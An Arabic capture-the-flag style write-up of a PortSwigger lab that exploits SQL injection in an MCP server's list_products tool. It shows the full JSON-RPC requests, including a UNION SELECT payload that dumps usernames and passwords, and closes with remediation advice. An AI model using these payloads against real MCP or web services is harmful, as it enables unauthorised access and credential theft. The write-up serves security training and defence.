# [SQL injection in an MCP server tool](https://portswigger.net/web-security/mcp/lab-sql-injection-in-an-mcp-tool)

## **`الهدف`**
استخدم سيرفر `MCP` لاسترجاع كلمة مرور حساب `administrator` ، ثم قم بتسجيل الدخول إليه.
## **`خطوات الحل`**
سنقوم أولًا بإرسال طلب تهيئة إلى `/mcp`
```http
POST /mcp HTTP/2
Host: 0a1f004503bb99738000fd0900de002e.web-security-academy.net
Cookie: session=LymOI3bmZl9BlUwVYOfigewcWXTUiLlQ
Authorization: Bearer 1mFf1uotoLYmtH2lqEtlmlhuwrls9HIl
Content-Type: application/json
Content-Length: 157

{"jsonrpc":"2.0","id":1,"method":"initialize","params":{"protocolVersion":"2025-06-18","capabilities":{},"clientInfo":{"name":"repeater","version":"1.0"}}}
```

وسنجد أن الاستجابة تدل على النجاح
```http
HTTP/2 200 OK
Content-Type: application/json; charset=utf-8
X-Frame-Options: SAMEORIGIN
Content-Length: 164

{"jsonrpc":"2.0","id":1,"result":{"protocolVersion":"2025-06-18","capabilities":{"tools":{"listChanged":false}},"serverInfo":{"name":"shop-mcp","version":"1.0.0"}}}
```

بعد ذلك سنقوم بتعديل الطلب لعرض الأدوات
```http
POST /mcp HTTP/2
Host: 0ad500ce03be878082b5d384000700e3.web-security-academy.net
Cookie: session=rIUTpWOsRaRaEtQhZoao7jsy2DlVSzrE
Content-Type: application/json
Accept: application/json, text/event-stream
Content-Length: 46

{"jsonrpc":"2.0","id":2,"method":"tools/list"}
```

وعن طريق فحص الاستجابة
```http
HTTP/2 200 OK
Content-Type: application/json; charset=utf-8
X-Frame-Options: SAMEORIGIN
Content-Length: 647

{"jsonrpc":"2.0","id":2,"result":{"tools":[{"name":"list_products","title":"List products","description":"Lists the products currently for sale. Optionally filter by category, for example \"Gifts\".","inputSchema":{"type":"object","properties":{"category":{"description":"Only return products in this category","type":"string"}},"required":[],"additionalProperties":false}},{"name":"get_product","title":"Get product","description":"Gets the details of a single product by its ID.","inputSchema":{"type":"object","properties":{"productId":{"description":"The product ID","type":"string"}},"required":["productId"],"additionalProperties":false}}]}}
```

سنجد أن أداة `list_products` تأخد معامل إختياري بإسم `category` بالرغم من أنه إذا توجهنا إلى الموقع نفسه لن نجد هذا الخيار ظاهرًا فى الموقع.

والأن سنجرب `SQLi` عن طريق وضع `'` كقيمة لمعامل `category`
```http
POST /mcp HTTP/2
Host: 0ad500ce03be878082b5d384000700e3.web-security-academy.net
Cookie: session=rIUTpWOsRaRaEtQhZoao7jsy2DlVSzrE
Content-Type: application/json
Accept: application/json, text/event-stream
Content-Length: 111

{"jsonrpc":"2.0","id":3,"method":"tools/call","params":{"name":"list_products","arguments":{"category":"'"}}}
```

وسنلاحظ وجود رسالة خطأ في الاستجابة
```http
HTTP/2 200 OK
Content-Type: application/json; charset=utf-8
X-Frame-Options: SAMEORIGIN
Content-Length: 111

{"jsonrpc":"2.0","id":3,"result":{"content":[{"type":"text","text":"Failed to list products"}],"isError":true}}
```

وهذا يعنى أن المعامل قد تم وضعه مباشرة فى استعلام `SQL`

وبما أن الأداة تُعيد عمودين نصيين لكل منتج: `name` و `description`، فسنستخدم هجوم `UNION` لاسترجاع `usernames` و `passwords` من جدول `users`:
```http
POST /mcp HTTP/2
Host: 0ad500ce03be878082b5d384000700e3.web-security-academy.net
Cookie: session=rIUTpWOsRaRaEtQhZoao7jsy2DlVSzrE
Content-Type: application/json
Accept: application/json, text/event-stream
Content-Length: 158

{"jsonrpc":"2.0","id":4,"method":"tools/call","params":{"name":"list_products","arguments":{"category":"' UNION SELECT username, password FROM users--"}}}
```

وسنجد البيانات المطلوبة في الاستجابة
```http
HTTP/2 200 OK
Content-Type: application/json; charset=utf-8
X-Frame-Options: SAMEORIGIN
Content-Length: 339

{"jsonrpc":"2.0","id":4,"result":{"content":[{"type":"text","text":"[\n  {\n    \"name\": \"carlos\",\n    \"description\": \"osorfw8w84mccfc8y849\"\n  },\n  {\n    \"name\": \"administrator\",\n    \"description\": \"8ecpmlexz3sf62qfxqxv\"\n  },\n  {\n    \"name\": \"wiener\",\n    \"description\": \"peter\"\n  }\n]"}],"isError":false}}
```

وأخيرًأ سنقوم بتسجيل الدخول إلى حساب `administrator:8ecpmlexz3sf62qfxqxv` لننتهي من حل اللاب.
## **`ترقيع الثغرة`**
يجب أن يعتمد سيرفر `MCP` وتحديداً أداة `list_products` بشكل أساسي على الاستعلامات المجهزة `Prepared Statements` لفصل هيكل استعلام `SQL` عن قيمة المعامل `category` المدخلة، بحيث لا يتم دمجها مباشرة داخل الاستعلام، بل يتم إرسالها كبيانات منفصلة لكي تتعامل معها قاعدة البيانات كنص عادي وليس كأوامر برمجية.

ويجب التحقق من قيمة المعامل `category` ومطابقتها مع قائمة بيضاء محددة مسبقاً `Allowlist` على مستوى السيرفر `Server-Side` قبل تمريرها إلى قاعدة البيانات، مع تقييدها داخل الـ `inputSchema` الخاصة بالأداة باستخدام `enum` بدلاً من تركها كـ `string` مفتوح، بحيث يتم رفض أي طلب يحتوي على قيمة خارج الأقسام المعتمدة فوراً.

ويجب تقليص سطح الهجوم من خلال مراجعة وإزالة أي معاملات أو أدوات غير مستخدمة فعلياً من سيرفر `MCP`، فبما أن خيار التصفية عبر `category` غير متاح أصلاً في واجهة الموقع، يجب إزالته من أداة `list_products` لعدم ترك نقاط إدخال مخفية يمكن استغلالها.

ويجب استخدام الـ `WAF` كطبقة حماية أولية `Virtual Patching` لفحص طلبات `JSON-RPC` المرسلة إلى نقطة النهاية `/mcp` لاكتشاف الكلمات المفتاحية وأنماط الحقن مثل `UNION SELECT` وحظر الطلب قبل وصوله لمعالجة الـ `Backend`.

ويجب تطبيق معالجة آمنة للأخطاء `Generic Error Handling` داخل سيرفر `MCP`، بحيث يتم منع إرجاع رسائل أخطاء قاعدة البيانات الخام `Raw SQL Errors` أو أي تفاصيل تقنية داخل استجابات `JSON-RPC` عند حدوث خلل في الاستعلام، والاكتفاء بإرجاع رسالة خطأ عامة وموحدة، مع تسجيل التفاصيل التقنية للخطأ داخليًا في سجلات السيرفر `Server Logs` فقط، وذلك لمنع المهاجم من استنتاج بنية قاعدة البيانات أو التأكد من وجود ثغرة الحقن.

ويجب ألا يمتلك الحساب الذي يتصل به سيرفر `MCP` بقاعدة البيانات صلاحيات كاملة أو واسعة، حيث تقتصر صلاحياته فقط على الجداول التي تحتاجها أدواته فعلياً مثل جدول المنتجات `products` وبصلاحية القراءة `SELECT` فقط، ومنعه تماماً من الوصول إلى الجداول الحساسة مثل جدول المستخدمين `users`، ليكون ذلك طبقة حماية إضافية تمنع تسريب البيانات حتى في حال وقوع الثغرة.
